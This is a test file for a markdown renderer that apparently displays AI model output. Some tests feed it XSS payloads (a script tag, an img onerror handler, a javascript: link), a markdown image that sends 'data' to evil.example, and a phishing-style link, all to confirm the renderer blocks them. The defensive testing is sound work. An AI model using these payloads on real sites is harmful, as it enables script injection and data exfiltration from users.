import { describe, expect, it } from "vitest";
import { extractMath, renderMarkdown, repairTex } from "../markdown";

describe("renderMarkdown", () => {
  it("never lets raw HTML or scripts through", () => {
    const html = renderMarkdown('Hello <script>alert(1)</script><img src=x onerror=alert(1)> [x](javascript:alert(1))');
    const doc = new DOMParser().parseFromString(html, "text/html");
    expect(doc.querySelectorAll("script, img, iframe").length).toBe(0);
    const attrs = [...doc.querySelectorAll("*")].flatMap((el) => [...el.attributes].map((a) => `${a.name}=${a.value}`));
    expect(attrs.some((a) => a.startsWith("on") || a.includes("javascript:"))).toBe(false);
  });

  it("blocks images so model output can't trigger remote requests", () => {
    const html = renderMarkdown("![secret](https://evil.example/?q=data)");
    expect(html).not.toContain("<img");
    expect(html).not.toContain("evil.example");
  });

  it("renders inline and display maths with KaTeX, keeping underscores intact", () => {
    const html = renderMarkdown("The mean $\\mu_k$ and $$\\Sigma_k = \\frac{1}{N}\\sum_i x_i x_i^T$$");
    expect(html).toContain("katex");
    expect(html).toContain("katex-display");
    expect(html).not.toContain("<em>");
  });

  it("does not treat prices or code as maths", () => {
    expect(extractMath("It costs $5 and $10 today").math).toHaveLength(0);
    expect(renderMarkdown("`echo $HOME $PATH`")).toContain("$HOME");
  });

  it("turns valid citations into buttons and leaves out-of-range ones alone", () => {
    const html = renderMarkdown("Posterior is proportional to prior times likelihood [1], see also [2, 3] and [9].", { citations: 3 });
    expect(html.match(/data-cite="/g)).toHaveLength(3);
    expect(html).toContain("[9]");
  });

  it("opens links in a new tab without a referrer", () => {
    const html = renderMarkdown("[docs](https://example.org)");
    expect(html).toContain('target="_blank"');
    expect(html).toContain("noreferrer");
  });

  it("shows the real destination domain next to every link", () => {
    const html = renderMarkdown("[your university login](https://phish.example.net/login)");
    expect(html).toContain("(phish.example.net)");
  });

  it("repairs double-escaped LaTeX commands from model JSON but keeps real line breaks", () => {
    expect(repairTex("\\\\frac{a}{b} \\\\times 2")).toBe("\\frac{a}{b} \\times 2");
    expect(repairTex("a \\\\ b")).toBe("a \\\\ b");
  });
});
